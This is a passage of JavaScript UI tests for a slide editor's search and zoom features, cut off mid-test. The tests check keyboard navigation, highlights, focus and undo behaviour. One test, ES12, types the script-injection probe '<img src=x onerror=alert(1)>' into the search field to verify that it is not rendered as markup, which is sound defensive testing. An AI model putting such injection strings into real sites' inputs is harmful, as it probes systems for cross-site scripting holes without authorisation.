const _psnInput = () => _$("input[placeholder^='Search slides']");
const _psnRows = () => _$$("[data-search-row='1']").filter((r) => _hfeTocPanel()?.contains(r));
const _psnSelIdx = () => _psnRows().findIndex((r) => r.getAttribute("aria-selected") === "true");
const _psnCount = () => { const a = _$("[data-testid='search-count-pos']"), b = _$("[data-testid='search-count-total']"); return a && b ? `${a.textContent}|${b.textContent}` : null; };
// Give the first two slides of the first module a known word, then return to slide 1.
const _psnPrepare = async (t0 = "alpha zqxnav first", t1 = "beta ZQXNAV second") => {
  const past = _hooks().getHistoryCounts().past;
  const s0 = _pdSel();
  if (!s0) throw new Error("no module selected");
  _hooks().injectBlocks([_seH("PSN one"), _seT(t0)]);
  await _wait(120);
  document.activeElement?.blur?.();
  _key("ArrowRight");
  await _waitFor(() => { const s = _pdSel(); return s && s.itemId === s0.itemId && s.slideIdx === s0.slideIdx + 1; }, 1500)
    .catch(() => { throw new Error("the first module needs 2 or more slides"); });
  _hooks().injectBlocks([_seH("PSN two"), _seT(t1)]);
  await _wait(120);
  document.activeElement?.blur?.();
  _key("ArrowLeft");
  await _waitFor(() => _pdSame(_pdSel(), s0), 1500);
  return { past, s0 };
};
const _psnOpen = async (word) => {
  _key("e", { ctrlKey: true });
  await _waitFor(_hfeTocOpen, 2000);
  await _wait(150);
  _type(_psnInput(), word);
  await _wait(120);
};
uiSuite("present-search-nav", [
  { name: "PSN1: first result selected; Down/Up move and stop at the ends; count line; selected differs from current; highlight", fn: async () => {
    let p = null;
    try {
      p = await _psnPrepare();
      await _pdEnterPresent();
      await _psnOpen("zqxnav");
      await _waitFor(() => _psnRows().length === 2, 1500).catch(() => { throw new Error("expected 2 result rows, got " + _psnRows().length); });
      if (_psnSelIdx() !== 0) throw new Error("the first result is not selected");
      _seEq(_psnCount(), "1 / 2|2 slides", "count line");
      const cnt = _$("[data-testid='search-count']");
      if (parseFloat(getComputedStyle(cnt).fontSize) < 13) throw new Error("count line under 13 px");
      _key("ArrowUp"); await _wait(60);
      if (_psnSelIdx() !== 0) throw new Error("ArrowUp at the top moved the selection");
      _key("ArrowDown"); await _wait(60);
      if (_psnSelIdx() !== 1) throw new Error("ArrowDown did not select the second result");
      _seEq(_psnCount(), "2 / 2|2 slides", "count after ArrowDown");
      _key("ArrowDown"); await _wait(60);
      if (_psnSelIdx() !== 1) throw new Error("ArrowDown at the end moved the selection");
      const [cur, sel] = _psnRows();
      if (cur.style.borderLeft.indexOf("3px solid") < 0 || /transparent/.test(cur.style.borderLeft)) throw new Error("current-slide row lost its left bar");
      if (cur.style.outlineStyle && cur.style.outlineStyle !== "none") throw new Error("the current (not selected) row has the selection outline");
      if (!/solid/.test(sel.style.outline || "") || !/transparent/.test(sel.style.borderLeft)) throw new Error("the selected row does not look different from the current row");
      const hits = sel.querySelectorAll("[data-testid='search-hit']");
      if (!hits.length || [...hits].some((h) => h.textContent.toLowerCase() !== "zqxnav")) throw new Error("highlight text does not equal the query");
      if (hits[0].textContent !== "ZQXNAV") throw new Error("highlight does not keep the case");
      if ([...hits].some((h) => parseFloat(getComputedStyle(h).fontSize) < 13)) throw new Error("highlight under 13 px");
      _key("ArrowUp"); await _wait(60);
      if (_psnSelIdx() !== 0) throw new Error("ArrowUp did not move back");
      _key("ArrowDown"); await _wait(60);
      _key("Enter");
      await _waitFor(() => !_hfeTocOpen(), 1500).catch(() => { throw new Error("Enter did not close the panel"); });
      await _waitFor(() => { const s = _pdSel(); return s && s.itemId === p.s0.itemId && s.slideIdx === p.s0.slideIdx + 1; }, 1500)
        .catch(() => { throw new Error("Enter did not open the selected (second) result"); });
      if (_$("header")) throw new Error("Enter left Present");
    } finally { await _exitFullscreen(); if (p) await _mrdUndoTo(p.past); }
  }},
  { name: "PSN1G: Present search shows the same preview grid; arrows select a card; Enter opens it", fn: async () => {
    let p = null;
    try {
      p = await _psnPrepare();
      await _pdEnterPresent();
      await _psnOpen("zqxnav");
      const cards = () => _$$("[data-testid='present-search-card']");
      await _waitFor(() => _$("[data-testid='present-search-grid']") && cards().length === 2, 1500).catch(() => { throw new Error("expected 2 grid cards, got " + cards().length); });
      if (cards()[0].getAttribute("aria-selected") !== "true") throw new Error("the first card is not selected");
      if (!cards()[0].querySelector("[data-testid='search-hit']")) throw new Error("no highlighted hit on a card");
      _key("ArrowDown"); await _wait(80);
      if (cards()[1].getAttribute("aria-selected") !== "true") throw new Error("ArrowDown did not select the second card");
      _click(_$("[data-testid='present-search-grid-toggle']"));
      await _waitFor(() => !_$("[data-testid='present-search-grid']"), 1500).catch(() => { throw new Error("Canvas button did not hide the grid"); });
      _click(_$("[data-testid='present-search-grid-toggle']"));
      await _waitFor(() => _$("[data-testid='present-search-grid']") && cards()[1].getAttribute("aria-selected") === "true", 1500).catch(() => { throw new Error("Grid button did not bring the grid back"); });
      _psnInput().focus();
      _key("Enter");
      await _waitFor(() => !_$("[data-testid='present-search-grid']"), 1500).catch(() => { throw new Error("grid still shown after Enter"); });
      await _waitFor(() => { const s = _pdSel(); return s && s.itemId === p.s0.itemId && s.slideIdx === p.s0.slideIdx + 1; }, 1500)
        .catch(() => { throw new Error("Enter did not open the selected card"); });
    } finally { await _exitFullscreen(); if (p) await _mrdUndoTo(p.past); }
  }},
  { name: "PSN1K: slide keys do not act on the slide behind the Present grid", fn: async () => {
    let p = null;
    try {
      p = await _psnPrepare();
      await _pdEnterPresent();
      await _psnOpen("zqxnav");
      await _waitFor(() => _$("[data-testid='present-search-grid']"), 1500).catch(() => { throw new Error("no Present grid"); });
      const s0 = _pdSel(), past0 = _hooks().getHistoryCounts().past;
      _psnInput().blur();
      _esPress("ArrowRight"); _esPress("Delete");
      await _wait(250);
      if (!_pdSame(_pdSel(), s0)) throw new Error("a slide key moved the hidden slide");
      if (_hooks().getHistoryCounts().past !== past0) throw new Error("a slide key made an undo step");
      if (document.activeElement !== _psnInput()) throw new Error("focus did not return to the search field");
      const g = _$("[data-testid='present-search-grid']");
      for (let i = 0; i < 3; i++) g.dispatchEvent(new WheelEvent("wheel", { deltaY: 400, bubbles: true, cancelable: true }));
      await _wait(300);
      if (!_pdSame(_pdSel(), s0)) throw new Error("the wheel moved the hidden slide");
      const tb = _$(".vela-fs-toolbar button");
      if (!tb) throw new Error("no Present toolbar button");
      const r = tb.getBoundingClientRect(), hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
      if (!hit || !tb.closest(".vela-fs-toolbar").contains(hit)) throw new Error("the grid covers the Present toolbar");
    } finally { await _exitFullscreen(); if (p) await _mrdUndoTo(p.past); }
  }},
  { name: "PSN1b: results in rank order, not tree order (exact phrase before spread words)", fn: async () => {
    let p = null;
    try {
      p = await _psnPrepare("zqxra and other words then zqxrb", "the zqxra zqxrb phrase");
      await _pdEnterPresent();
      await _psnOpen("zqxra zqxrb");
      await _waitFor(() => _psnRows().length === 2, 1500).catch(() => { throw new Error("expected 2 result rows, got " + _psnRows().length); });
      const r = _psnRows().map((x) => /PSN two/.test(x.textContent) ? "two" : /PSN one/.test(x.textContent) ? "one" : "?");
      _seEq(r.join(","), "two,one", "Present result order");
    } finally { await _exitFullscreen(); if (p) await _mrdUndoTo(p.past); }
  }},
  { name: "PSN2: no matches; Enter does nothing; Esc clears, then closes; Present stays", fn: async () => {
    try {
      await _pdEnterPresent();
      const before = _pdSel();
      await _psnOpen("zqxnomatch000");
      await _waitFor(() => _$("[data-testid='search-no-matches']"), 1500).catch(() => { throw new Error("no 'No matches' state"); });
      _seEq(_psnCount(), "0 / 0|0 slides", "count line with no match");
      _key("ArrowDown"); _key("Enter"); await _wait(150);
      if (!_hfeTocOpen() || !_pdSame(_pdSel(), before)) throw new Error("Enter with no result changed something");
      _key("Escape"); await _wait(120);
      if (_psnInput().value !== "" || _$("[data-testid='search-count']")) throw new Error("Esc did not clear the query and the count line");
      if (!_hfeTocOpen()) throw new Error("the first Esc closed the panel");
      _key("Escape");
      await _waitFor(() => !_hfeTocOpen(), 1500).catch(() => { throw new Error("the second Esc did not close the panel"); });
      if (_$("header")) throw new Error("Esc left Present");
    } finally { await _exitFullscreen(); }
  }},
  { name: "PSN3: detour rows come after the normal rows in the same order; Enter on one starts the detour", fn: async () => {
    let past = null;
    try {
      past = await _pdPrepare();
      _hooks().injectBlocks([_seH("PSN visible"), _seT("visible zqxdetour text")]);
      await _wait(120);
      await _pdEnterPresent();
      await _psnOpen("zqxdetour");
      await _waitFor(() => _psnRows().length === 2, 1500).catch(() => { throw new Error("expected 1 normal + 1 detour row, got " + _psnRows().length); });
      const rows = _psnRows();
      if (rows[0].getAttribute("data-testid") === "toc-detour-row" || rows[1].getAttribute("data-testid") !== "toc-detour-row") throw new Error("detour row is not after the normal row");
      _key("ArrowDown"); await _wait(60);
      if (_psnSelIdx() !== 1) throw new Error("ArrowDown did not reach the detour row");
      _key("Enter");
      await _waitFor(() => !_$("[data-testid='present-search-grid']") && _pdOnSlide("PDBACKUP"), 1500).catch(() => { throw new Error("Enter on the detour row did not show the hidden slide"); });
      if (_slideCounterEl()) throw new Error("the detour slide shows a slide number");
    } finally { await _exitFullscreen(); if (past != null) await _mrdUndoTo(past); }
  }},
  { name: "PSN4: the selected row scrolls into view", fn: async () => {
    try {
      await _pdEnterPresent();
      await _psnOpen("e");
      const n = _psnRows().length;
      if (!n) throw new Error("no results for a one-letter query");
      for (let i = 0; i < Math.min(n - 1, 40); i++) { _key("ArrowDown"); await _wait(25); }
      await _wait(150);
      const sel = _psnRows()[_psnSelIdx()];
      const box = _hfeTocPanel().querySelector("[data-scroll-container]").getBoundingClientRect(), r = sel.getBoundingClientRect();
      if (r.top < box.top - 1 || r.bottom > box.bottom + 1) throw new Error(`selected row is out of view (row ${r.top}-${r.bottom}, list ${box.top}-${box.bottom})`);
      if (_psnSelIdx() !== Math.min(n - 1, 40)) throw new Error("selection index wrong");
    } finally { await _exitFullscreen(); }
  }},
], { setup: _selectFirstModule });

// v13.81 editor search: field at the top of the slide list; rows replace the
// tree while a query is typed; Ctrl+E / "/" keys; opening keeps query + focus.
const _esInput = () => _$("[data-testid='editor-search-input']");
const _esRows = () => _$$("[data-testid='editor-search-row']");
const _esSelIdx = () => _esRows().findIndex((r) => r.getAttribute("aria-selected") === "true");
const _esCount = () => { const a = _$("[data-testid='editor-search-count-pos']"), b = _$("[data-testid='editor-search-count-total']"); return a && b ? `${a.textContent}|${b.textContent}` : null; };
const _esTreeShown = () => { const t = _$("[data-testid='toc-tree']"); return !!t && t.offsetParent !== null; };
const _esFocused = () => !!_esInput() && document.activeElement === _esInput();
const _esPast = () => _hooks().getHistoryCounts().past;
const _esType = async (word) => { _type(_esInput(), word); await _wait(120); };
const _esPress = (key, opts) => { const ev = new KeyboardEvent("keydown", { key, bubbles: true, cancelable: true, ...(opts || {}) }); (document.activeElement || document.body).dispatchEvent(ev); return ev; };
const _esClear = async () => { const i = _esInput(); if (i && i.value) { _type(i, ""); await _wait(80); } document.activeElement?.blur?.(); };
const _esShowToc = async () => { if (_$("[data-testid='toc-tree']")) return; document.activeElement?.blur?.(); _key("["); await _waitFor(() => _$("[data-testid='toc-tree']"), 1500).catch(() => {}); };
const _esStart = async () => { await _exitFullscreen(); await _esShowToc(); await _esClear(); await _selectFirstModule(); };
const _esEnd = async (past) => { await _exitFullscreen(); await _esShowToc(); await _esClear(); if (past != null) await _mrdUndoTo(past); await _selectFirstModule(); };
uiSuite("editor-search", [
  { name: "ES1: field renders at the top of the editor list, not in Present", fn: async () => {
    try {
      await _esStart();
      const i = _esInput();
      if (!i) throw new Error("no editor search field");
      if (i.placeholder !== "Search slides… (Ctrl+E)") throw new Error("placeholder: " + i.placeholder);
      if (parseFloat(getComputedStyle(i).fontSize) < 13) throw new Error("field text under 13 px");
      // The whole sticky box (not only the input) must end above the first row,
      // and a point at the top of that row must hit the row, not the field.
      const tree = _$("[data-testid='toc-tree']"), box = _$("[data-testid='editor-search']");
      const sc = box.parentElement;
      sc.scrollTop = 0; await _wait(60);
      if (box.getBoundingClientRect().bottom > tree.getBoundingClientRect().top + 1) throw new Error("the field covers the tree");
      const fr = tree.querySelector(".concept-row").getBoundingClientRect();
      if (!tree.querySelector(".concept-row").contains(document.elementFromPoint(fr.left + 40, fr.top + 2))) throw new Error("the field covers the first section row");
      if (getComputedStyle(box).backgroundColor.replace(/\s/g, "").match(/rgba\(.*,0(\.\d+)?\)$/)) throw new Error("the field background is not opaque");
      if (!_esTreeShown() || _esRows().length) throw new Error("idle field must show the tree and no rows");
      await _pdEnterPresent();
      if (_esInput()) throw new Error("the editor field renders in Present");
      if (_$$("input[placeholder^='Search slides']").length > 1) throw new Error("two search fields in Present");
    } finally { await _esEnd(null); }
  }},
  { name: "ES2: typing shows rows with highlight, count, section header; no matches; clear button", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _psnPrepare();
      await _esType("zqxnav");
      await _waitFor(() => _esRows().length === 2, 1500).catch(() => { throw new Error("expected 2 rows, got " + _esRows().length); });
      if (_esTreeShown()) throw new Error("the tree shows while a query is typed");
      if (!_$("[data-testid='toc-tree']")) throw new Error("the tree unmounted while a query is typed");
      _seEq(_esCount(), "1 / 2|2 slides", "count line");
      if (_esSelIdx() !== 0) throw new Error("the first row is not selected");
      if (!_$("[data-testid='editor-search-section']")) throw new Error("no section header");
      const hits = _$$("[data-testid='editor-search-results'] [data-testid='search-hit']");
      if (!hits.length || hits.some((h) => h.textContent.toLowerCase() !== "zqxnav")) throw new Error("highlight text does not equal the query");
      if (!hits.some((h) => h.textContent === "ZQXNAV")) throw new Error("highlight does not keep the case");
      const box = _$("[data-testid='editor-search']");
      for (const el of [box, _$("[data-testid='editor-search-results']")]) for (const n of [el, ...el.querySelectorAll("*")]) {
        if ([...n.childNodes].some((c) => c.nodeType === 3 && c.nodeValue.trim()) && parseFloat(getComputedStyle(n).fontSize) < 13) throw new Error(`text under 13 px: "${n.textContent.slice(0, 30)}"`);
      }
      await _esType("zqxnomatch000");
      await _waitFor(() => _$("[data-testid='editor-search-no-matches']"), 1500).catch(() => { throw new Error("no 'No matches' state"); });
      _seEq(_esCount(), "0 / 0|0 slides", "count with no match");
      _click(_$("[data-testid='editor-search-clear']"));
      await _waitFor(() => _esInput().value === "" && _esTreeShown(), 1500).catch(() => { throw new Error("clear button did not clear and show the tree"); });
      if (!_esFocused()) throw new Error("clear button did not keep focus in the field");
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ES3: Up/Down stop at the ends; Enter opens and keeps query + focus + rows; no undo step; Esc clears then blurs", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _psnPrepare();
      const mark = _esPast();
      await _esType("zqxnav");
      await _waitFor(() => _esRows().length === 2, 1500);
      _key("ArrowUp"); await _wait(60);
      if (_esSelIdx() !== 0) throw new Error("ArrowUp at the top moved the selection");
      _key("ArrowDown"); await _wait(60);
      _key("ArrowDown"); await _wait(60);
      if (_esSelIdx() !== 1) throw new Error("ArrowDown did not stop at the last row");
      _key("Enter");
      await _waitFor(() => { const s = _pdSel(); return s && s.itemId === p.s0.itemId && s.slideIdx === p.s0.slideIdx + 1; }, 1500).catch(() => { throw new Error("Enter did not open the second row"); });
      await _wait(150);
      if (!_esFocused()) throw new Error("focus left the field after Enter");
      if (_esInput().value !== "zqxnav" || _esRows().length !== 2 || _esSelIdx() !== 1) throw new Error("query, rows or selection changed after Enter");
      _key("ArrowUp"); await _wait(60);
      _key("Enter");
      await _waitFor(() => _pdSame(_pdSel(), p.s0), 1500).catch(() => { throw new Error("Enter did not open the first row"); });
      if (_esPast() !== mark) throw new Error(`search/open made an undo step (${mark} -> ${_esPast()})`);
      _key("ArrowDown"); await _wait(60); _key("Enter"); await _wait(150);
      _key("Escape");
      await _waitFor(() => _esInput().value === "" && _esTreeShown(), 1500).catch(() => { throw new Error("Esc did not clear the query"); });
      if (!_esFocused()) throw new Error("the first Esc left the field");
      await _wait(250);
      const row = _$("[data-testid='toc-tree'] [data-testid='toc-slide-row'][aria-selected='true']");
      if (!row) throw new Error("no active slide row after Esc");
      const sc = _$("[data-testid='editor-search']").parentElement.getBoundingClientRect(), fb = _$("[data-testid='editor-search']").getBoundingClientRect(), r = row.getBoundingClientRect();
      if (r.top < fb.bottom - 1 || r.bottom > sc.bottom + 1) throw new Error(`opened slide row not in view (row ${r.top}-${r.bottom}, view ${fb.bottom}-${sc.bottom})`);
      _key("Escape"); await _wait(100);
      if (_esFocused()) throw new Error("the second Esc did not leave the field");
      if (!_esTreeShown()) throw new Error("the second Esc closed the list");
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ES4: a click on a row opens it and returns focus to the field", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _psnPrepare();
      await _esType("zqxnav");
      await _waitFor(() => _esRows().length === 2, 1500);
      _click(_esRows()[1]);
      await _waitFor(() => { const s = _pdSel(); return s && s.itemId === p.s0.itemId && s.slideIdx === p.s0.slideIdx + 1; }, 1500).catch(() => { throw new Error("click did not open the row"); });
      await _wait(100);
      if (!_esFocused() || _esInput().value !== "zqxnav" || _esSelIdx() !== 1) throw new Error("click did not keep focus, query and selection");
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ES5: a hidden slide is a normal row with the HIDDEN mark and opens", fn: async () => {
    let past = null;
    try {
      await _esStart();
      past = await _pdPrepare();
      const s0 = _pdSel();
      await _esType("zqxdetour");
      await _waitFor(() => _esRows().length === 1, 1500).catch(() => { throw new Error("hidden slide not listed"); });
      const row = _esRows()[0];
      if (!row.querySelector("[data-testid='search-hidden-slide']")) throw new Error("no HIDDEN mark");
      if (!row.querySelector("[data-testid='toc-hidden-block']")) throw new Error("no HIDDEN BLOCK tag");
      _key("Enter");
      await _waitFor(() => { const s = _pdSel(); return s && s.itemId === s0.itemId && s.slideIdx === s0.slideIdx + 1; }, 1500).catch(() => { throw new Error("Enter did not open the hidden slide"); });
      await _waitFor(() => _pdOnSlide("PDBACKUP"), 1500).catch(() => { throw new Error("the hidden slide is not on screen"); });
    } finally { await _esEnd(past); }
  }},
  { name: "ES6: a notes-only match shows the NOTES snippet and opens", fn: async () => {
    let past = null;
    try {
      await _esStart();
      past = _esPast();
      const s0 = _pdSel();
      _hooks().injectBlocks([_seH("ES notes slide")], { notes: "speaker hint zqxnotes here" });
      await _wait(150);
      _key("ArrowRight"); await _wait(150); document.activeElement?.blur?.();
      await _esType("zqxnotes");
      await _waitFor(() => _esRows().length === 1, 1500).catch(() => { throw new Error("notes match not listed"); });
      const row = _esRows()[0];
      if (!row.querySelector("[data-testid='search-notes-badge']")) throw new Error("no NOTES badge");
      if (!/zqxnotes/.test(row.querySelector("[data-testid='toc-snippet']")?.textContent || "")) throw new Error("snippet does not show the notes text");
      _key("Enter");
      await _waitFor(() => _pdSame(_pdSel(), s0), 1500).catch(() => { throw new Error("Enter did not open the notes match"); });
    } finally { await _esEnd(past); }
  }},
  { name: "ES7: a section-name match shows a SECTION row; a folded section unfolds on open", fn: async () => {
    let past = null;
    try {
      await _esStart();
      past = _esPast();
      const head = _$(".concept-row");
      head.querySelector("[data-testid='toc-section-title']").dispatchEvent(new MouseEvent("dblclick", { bubbles: true }));
      const inp = await _waitFor(() => _$("input[placeholder='Section name']"), 1500);
      _type(inp, "Zqxsect area");
      inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
      await _waitFor(() => !_$("input[placeholder='Section name']"), 1500);
      const caret = _$(".concept-row [aria-label^='Collapse section']");
      _click(caret);
      await _waitFor(() => _$(".concept-row [aria-label^='Expand section']"), 1500).catch(() => { throw new Error("could not fold the section"); });
      await _esType("zqxsect");
      await _waitFor(() => _esRows().length === 1, 1500).catch(() => { throw new Error("section match not listed, rows " + _esRows().length); });
      if (!_esRows()[0].querySelector("[data-testid='search-section-badge']")) throw new Error("no SECTION badge");
      if (!_$("[data-testid='editor-search-section'] [data-testid='search-hit']")) throw new Error("section header has no highlight");
      _key("Enter"); await _wait(150);
      _key("Escape");
      await _waitFor(() => _esTreeShown() && _$(".concept-row [aria-label^='Collapse section']"), 1500).catch(() => { throw new Error("the folded section did not unfold on open"); });
      if (!_$("[data-testid='toc-tree'] [data-testid='toc-slide-row'][aria-selected='true']")) throw new Error("no active slide row after open");
    } finally {
      await _esClear();
      const folded = _$(".concept-row [aria-label^='Expand section']");
      if (folded) { _click(folded); await _wait(80); }
      await _esEnd(past);
    }
  }},
  { name: "ES8: a slide in a collapsed lane is a normal row and opens", fn: async () => {
    let p = null, lane = false;
    try {
      await _esStart();
      p = await _psnPrepare();
      lane = _hooks().toggleSelectedLaneForTest(); await _wait(120);
      await _esType("zqxnav");
      await _waitFor(() => _esRows().length === 2, 1500).catch(() => { throw new Error("collapsed-lane slides not listed"); });
      _key("ArrowDown"); await _wait(60); _key("Enter");
      await _waitFor(() => { const s = _pdSel(); return s && s.itemId === p.s0.itemId && s.slideIdx === p.s0.slideIdx + 1; }, 1500).catch(() => { throw new Error("Enter did not open the collapsed-lane slide"); });
    } finally { if (lane) { _hooks().toggleSelectedLaneForTest(); await _wait(80); } await _esEnd(p && p.past); }
  }},
  { name: "ES9: Ctrl+E state machine and the / key", fn: async () => {
    try {
      await _esStart();
      _key("[");
      await _waitFor(() => !_esInput(), 1500).catch(() => { throw new Error("[ did not collapse the list"); });
      let ev = _esPress("e", { ctrlKey: true });
      await _waitFor(() => _esTreeShown() && _esFocused(), 1500).catch(() => { throw new Error("Ctrl+E (collapsed) did not open and focus"); });
      if (!ev.defaultPrevented) throw new Error("Ctrl+E not prevented");
      _esPress("e", { ctrlKey: true });
      await _waitFor(() => !_esInput(), 1500).catch(() => { throw new Error("Ctrl+E in the field did not collapse"); });
      _esPress("e", { metaKey: true });
      await _waitFor(() => _esFocused(), 1500).catch(() => { throw new Error("Cmd+E (collapsed) did not open and focus"); });
      _type(_esInput(), "abc"); await _wait(60);
      document.activeElement?.blur?.();
      _esPress("e", { ctrlKey: true });
      await _waitFor(_esFocused, 1500).catch(() => { throw new Error("Ctrl+E (open, not focused) did not focus"); });
      if (!_esTreeShown() && !_esRows().length && !_$("[data-testid='editor-search-no-matches']")) throw new Error("list closed");
      const i = _esInput();
      if (i.selectionStart !== 0 || i.selectionEnd !== i.value.length) throw new Error("Ctrl+E did not select the field text");
      await _esClear();
      ev = _esPress("/");
      await _waitFor(_esFocused, 1500).catch(() => { throw new Error("/ did not focus the field"); });
      if (!ev.defaultPrevented) throw new Error("/ not prevented (it would be typed)");
      ev = _esPress("/");
      if (ev.defaultPrevented) throw new Error("/ typed in the field was prevented");
      document.activeElement?.blur?.();
      _key("[");
      await _waitFor(() => !_esInput(), 1500);
      _esPress("/");
      await _waitFor(() => _esTreeShown() && _esFocused(), 1500).catch(() => { throw new Error("/ (collapsed) did not open and focus"); });
    } finally { await _esEnd(null); }
  }},
  { name: "ES10: / and Ctrl+E do nothing while typing in another field", fn: async () => {
    const els = [document.createElement("input"), document.createElement("textarea"), document.createElement("div")];
    els[2].contentEditable = "true";
    try {
      await _esStart();
      for (const el of els) {
        document.body.appendChild(el); el.focus();
        const a = _esPress("/"), b = _esPress("e", { ctrlKey: true });
        await _wait(120);
        if (_esFocused() || a.defaultPrevented || b.defaultPrevented) throw new Error(`a key acted while typing in ${el.tagName}`);
        if (!_esTreeShown()) throw new Error(`Ctrl+E in ${el.tagName} collapsed the list`);
        el.remove();
      }
    } finally { els.forEach((el) => el.remove()); await _esEnd(null); }
  }},
  { name: "ES11: editor shortcuts do not fire while the field has focus", fn: async () => {
    let p = null;
    const darkKey = () => T.bg;
    try {
      await _esStart();
      p = await _psnPrepare();
      const mark = _esPast(), fut = _hooks().getHistoryCounts().future, sel = _pdSel(), bg = darkKey();
      for (const q of ["", "zqxnomatch000"]) {
        await _esType(q); _esInput().focus();
        for (const [k, o] of [["Delete"], ["Backspace"], ["ArrowDown"], ["ArrowRight"], ["ArrowLeft"], ["z", { ctrlKey: true }], ["y", { ctrlKey: true }], ["c", { ctrlKey: true }], ["v", { ctrlKey: true }], ["f"], ["e"], ["n"], ["g"], ["s"], ["d"], ["r"], ["?"], ["["], [" "], ["F5"]]) {
          _esPress(k, o); await _wait(40);
        }
        await _wait(200);
        if (!_esFocused()) throw new Error("focus left the field");
        if (!_pdSame(_pdSel(), sel)) throw new Error("the selected slide changed");
        if (_esPast() !== mark || _hooks().getHistoryCounts().future !== fut) throw new Error("the history changed (undo/redo or a deck edit fired)");
        if (!_$("header")) throw new Error("Present started");
        if (darkKey() !== bg) throw new Error("the theme changed");
        if (!_$("[data-testid='toc-tree']")) throw new Error("the list collapsed");
        if ((document.body.textContent || "").includes("Toggle navigator panel")) throw new Error("the shortcut help opened");
      }
      // Probe check: the same key event sent outside the field does move the
      // slide, so a shortcut that fires in the field would be seen above.
      document.activeElement?.blur?.();
      _esPress("ArrowRight");
      await _waitFor(() => !_pdSame(_pdSel(), sel), 1500).catch(() => { throw new Error("probe check: ArrowRight outside the field did not move the slide"); });
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ES12: special characters and a 2000-character query do not throw", fn: async () => {
    try {
      await _esStart();
      for (const q of ["( [ * \\ < > & \"", ".*+?^${}|", "🙈", "<img src=x onerror=alert(1)>", "a".repeat(2000), "İ"]) {
        await _esType(q);
        if (!_esCount()) throw new Error("no count line for " + q.slice(0, 20));
        if (_$("[data-testid='editor-search'] img, [data-testid='editor-search-results'] img")) throw new Error("query became markup");
      }
      const t0 = performance.now(); await _esType("e".repeat(2000)); if (performance.now() - t0 > 1000) throw new Error("2000-char query too slow");
    } finally { await _esEnd(null); }
  }},
  // Review fix F5: the field sits under the modal backdrop, so a key must not
  // move focus there (typed text would go into a hidden field).
  { name: "ES13: / , Ctrl+E and [ do nothing while a modal dialog (Keyboard Shortcuts) is open", fn: async () => {
    try {
      await _esStart();
      document.activeElement?.blur?.();
      _esPress("?");
      await _waitFor(() => _$("[data-vela-modal]"), 1500).catch(() => { throw new Error("Keyboard Shortcuts dialog did not open"); });
      const focus0 = document.activeElement;
      for (const [k, o] of [["/", null], ["e", { ctrlKey: true }], ["e", { metaKey: true }], ["[", null]]) {
        const ev = _esPress(k, o);
        await _wait(120);
        if (_esFocused() || document.activeElement !== focus0) throw new Error(`${k} moved focus behind the modal`);
        if (ev.defaultPrevented) throw new Error(`${k} acted behind the modal`);
        if (!_esTreeShown()) throw new Error(`${k} collapsed the list behind the modal`);
      }
      _esPress("a"); _esPress("b"); await _wait(80);
      if (_esInput().value !== "") throw new Error("typed text went into the search field");
    } finally {
      if (_$("[data-vela-modal]")) { _click("[data-vela-modal]"); await _waitFor(() => !_$("[data-vela-modal]"), 1500).catch(() => {}); }
      await _esEnd(null);
    }
  }},
], { setup: _selectFirstModule });

// ── Editor search: amber outline on the matched block (flashBlock) ──
const _esfFlashed = () => _$$("[data-search-flash='1']");
// Slide 0 of the first module: heading + two text blocks; slide 1: a "cols"
// slide with L / R column blocks. Returns { past, s0, s1 } (past = undo mark).
const _esfPrep = async () => {
  const past = _esPast();
  _hooks().injectBlocks([_seH("ESF title zqxfltitle"), { type: "text", text: "plain first" }, { type: "text", text: "second zqxflblk" }]);
  await _wait(150);
  const s0 = _pdSel();
  _key("ArrowRight"); await _wait(150);
  _hooks().injectBlocks([_seH("ESF cols")], { layout: "cols", L: [{ type: "text", text: "left zqxflleft" }], R: [{ type: "text", text: "right first" }, { type: "text", text: "right zqxflright" }] });
  await _wait(150);
  const s1 = _pdSel();
  if (!s0 || !s1 || s0.itemId !== s1.itemId || s0.slideIdx + 1 !== s1.slideIdx) throw new Error("prep: the first module needs 2+ slides");
  document.activeElement?.blur?.();
  return { past, s0, s1 };
};
const _esfOpen = async (q, want) => {
  _type(_esInput(), q); await _wait(120);
  await _waitFor(() => _esRows().length === 1, 1500).catch(() => { throw new Error(`no single row for ${q}`); });
  _key("Enter");
  await _waitFor(() => _pdSame(_pdSel(), want), 1500).catch(() => { throw new Error(`Enter did not open ${q}`); });
};
// v13.98 zoom overlay: takes the slide background, so a light slide's SVG text stays readable.
uiSuite("zoom-overlay-bg", [
  { name: "ZB1: the zoom overlay background follows a light slide; the badge opens it; Esc closes it", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _exitFullscreen(); await _selectFirstModule();
      _hooks().injectBlocks([{ type: "svg", markup: '<svg viewBox="0 0 100 40" xmlns="http://www.w3.org/2000/svg"><text x="5" y="25" fill="{{color}}">zqxzoom</text></svg>' }], { bg: "#f5f5f0", bgGradient: "" });
      await _wait(300);
      const z = await _waitFor(() => _$("[data-vela-zoomable]"), 2000).catch(() => { throw new Error("no zoomable block: " + document.querySelectorAll("[data-vela-zoomable]").length + " in DOM, svg text " + document.body.textContent.includes("zqxzoom")); });
      _click(z.querySelector("[data-zoom-badge]"));
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      const bg = getComputedStyle(ov).backgroundColor;
      if (bg !== "rgb(245, 245, 240)") throw new Error("overlay background is " + bg + ", not the light slide color");
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("Esc did not close the zoom"); });
    } finally { if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
  { name: "ZB3: a dark gradient slide gets a dark opaque overlay with the slide gradient, and Esc returns focus to the badge", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _exitFullscreen(); await _selectFirstModule();
